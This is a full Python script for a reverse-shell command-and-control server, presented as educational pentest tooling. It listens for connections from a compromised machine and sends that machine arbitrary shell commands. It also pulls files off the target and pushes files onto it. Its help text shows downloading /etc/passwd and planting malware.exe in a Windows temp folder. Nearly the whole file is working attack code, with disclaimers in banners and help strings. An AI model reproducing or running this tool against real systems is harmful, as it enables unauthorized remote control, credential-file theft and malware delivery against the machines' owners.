#!/usr/bin/env python3
"""
Reverse Shell Server (Command & Control)
Educational purposes only - for ethical hacking and penetration testing training

This script runs on the attacker's machine and listens for incoming connections
from the compromised/target system.
"""

import socket
import json
import base64
import os


class Server:
    def __init__(self, host='0.0.0.0', port=4444):
        """
        Initialize the server with host and port.
        host: IP address to bind to (0.0.0.0 listens on all interfaces)
        port: Port number to listen on
        """
        self.host = host
        self.port = port
        self.connection = None
        self.address = None
        
    def start(self):
        """Start the server and listen for incoming connections."""
        # Create a socket object using IPv4 and TCP protocol
        listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        
        # Allow socket to be reused immediately after closing
        listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        
        # Bind the socket to the host and port
        listener.bind((self.host, self.port))
        
        # Listen for incoming connections (max 1 pending connection)
        listener.listen(1)
        print(f"[+] Server started on {self.host}:{self.port}")
        print("[*] Waiting for incoming connections...")
        
        # Accept a connection from client
        self.connection, self.address = listener.accept()
        print(f"[+] Connection established from {self.address[0]}:{self.address[1]}")
        
        # Start the command loop
        self.run_shell()
        
    def reliable_send(self, data):
        """
        Send data to client using JSON serialization.
        This ensures proper data formatting and prevents data corruption.
        """
        # Convert data to JSON string and encode to bytes
        json_data = json.dumps(data).encode()
        # Send all data
        self.connection.sendall(json_data)
        
    def reliable_receive(self):
        """
        Receive data from client using JSON deserialization.
        Handles fragmented data by accumulating until complete JSON is received.
        """
        json_data = b""
        while True:
            try:
                # Receive data in chunks
                chunk = self.connection.recv(1024)
                if not chunk:
                    break
                json_data += chunk
                # Try to parse JSON
                return json.loads(json_data.decode())
            except ValueError:
                # Incomplete JSON data, continue receiving
                continue
            except Exception as e:
                print(f"[-] Error receiving data: {e}")
                return None
                
    def execute_remotely(self, command):
        """
        Send command to client and receive the result.
        command: Dictionary containing command details
        """
        self.reliable_send(command)
        # Receive response from client
        return self.reliable_receive()
        
    def write_file(self, path, content):
        """
        Write received file content to disk.
        path: File path to save to
        content: Base64 encoded file content
        """
        try:
            # Decode base64 content and write to file
            with open(path, 'wb') as file:
                file.write(base64.b64decode(content))
            return f"[+] Successfully uploaded file to {path}"
        except Exception as e:
            return f"[-] Error writing file: {str(e)}"
            
    def read_file(self, path):
        """
        Read file from disk and encode for transfer.
        path: File path to read
        """
        try:
            # Read file in binary mode and encode to base64
            with open(path, 'rb') as file:
                return base64.b64encode(file.read()).decode()
        except Exception as e:
            return f"[-] Error reading file: {str(e)}"
            
    def run_shell(self):
        """
        Main command loop for interacting with the client.
        Provides a shell-like interface for remote command execution.
        """
        print("\n[*] Reverse shell session started!")
        print("[*] Type 'help' for available commands\n")
        
        while True:
            try:
                # Get command input from user
                command_input = input(f"shell@{self.address[0]}> ")
                
                if not command_input:
                    continue
                    
                # Parse command and arguments
                command_parts = command_input.split(' ', 1)
                command = command_parts[0].lower()
                args = command_parts[1] if len(command_parts) > 1 else ""
                
                # Handle local commands
                if command == 'help':
                    self.show_help()
                    continue
                    
                elif command == 'exit':
                    # Send exit command to client
                    self.execute_remotely({'command': 'exit'})
                    print("[*] Closing connection...")
                    self.connection.close()
                    break
                    
                # Handle file download (server receives file from client)
                elif command == 'download':
                    if not args:
                        print("[-] Usage: download <remote_path> [local_path]")
                        continue
                    paths = args.split(' ', 1)
                    remote_path = paths[0]
                    local_path = paths[1] if len(paths) > 1 else os.path.basename(remote_path)
                    
                    # Request file from client
                    result = self.execute_remotely({
                        'command': 'download',
                        'args': remote_path
                    })
                    
                    if result and not result.startswith('[-]'):
                        # Save received file
                        print(self.write_file(local_path, result))
                    else:
                        print(result if result else "[-] Failed to download file")
                        
                # Handle file upload (server sends file to client)
                elif command == 'upload':
                    if not args:
                        print("[-] Usage: upload <local_path> [remote_path]")
                        continue
                    paths = args.split(' ', 1)
                    local_path = paths[0]
                    remote_path = paths[1] if len(paths) > 1 else os.path.basename(local_path)
                    
                    # Read local file
                    file_content = self.read_file(local_path)
                    if not file_content.startswith('[-]'):
                        # Send file to client
                        result = self.execute_remotely({
                            'command': 'upload',
                            'args': remote_path,
                            'data': file_content
                        })
                        print(result if result else "[+] File uploaded successfully")
                    else:
                        print(file_content)
                        
                # Handle directory change command
                elif command == 'cd':
                    if not args:
                        print("[-] Usage: cd <directory>")
                        continue
                    result = self.execute_remotely({
                        'command': 'cd',
                        'args': args
                    })
                    print(result if result else "[+] Directory changed")
                    
                # Handle regular system commands
                else:
                    # Send command to client for execution
                    full_command = command_input
                    result = self.execute_remotely({
                        'command': 'exec',
                        'args': full_command
                    })
                    print(result if result else "[-] No output received")
                    
            except KeyboardInterrupt:
                print("\n[*] Interrupted by user")
                self.connection.close()
                break
            except Exception as e:
                print(f"[-] Error: {e}")
                continue
                
    def show_help(self):
        """Display help information for available commands."""
        help_text = """
Available Commands:
-------------------
<command>           Execute system command on target (e.g., ls, dir, whoami)
cd <directory>      Change directory on target system
download <remote> [local]  Download file from target to local machine
upload <local> [remote]    Upload local file to target machine
exit                Close the connection and exit
help                Show this help message

Examples:
---------
shell@192.168.1.10> whoami
shell@192.168.1.10> cd /tmp
shell@192.168.1.10> download /etc/passwd
shell@192.168.1.10> upload malware.exe C:\\Windows\\Temp\\malware.exe
"""
        print(help_text)


def main():
    """Main entry point for the server."""
    import argparse
    
    parser = argparse.ArgumentParser(
        description='Reverse Shell Server - Educational Use Only',
        epilog='WARNING: This tool is for educational and authorized testing purposes only!'
    )
    parser.add_argument(
        '-H', '--host',
        default='0.0.0.0',
        help='Host IP to bind to (default: 0.0.0.0)'
    )
    parser.add_argument(
        '-p', '--port',
        type=int,
        default=4444,
        help='Port to listen on (default: 4444)'
    )
    
    args = parser.parse_args()
    
    print("""
    ===========================================
       REVERSE SHELL SERVER (EDUCATIONAL)
    ===========================================
    WARNING: For authorized testing only!
    Unauthorized access to systems is illegal.
    ===========================================
    """)
    
    server = Server(args.host, args.port)
    try:
        server.start()
    except Exception as e:
        print(f"[-] Server error: {e}")


if __name__ == '__main__':
    main()
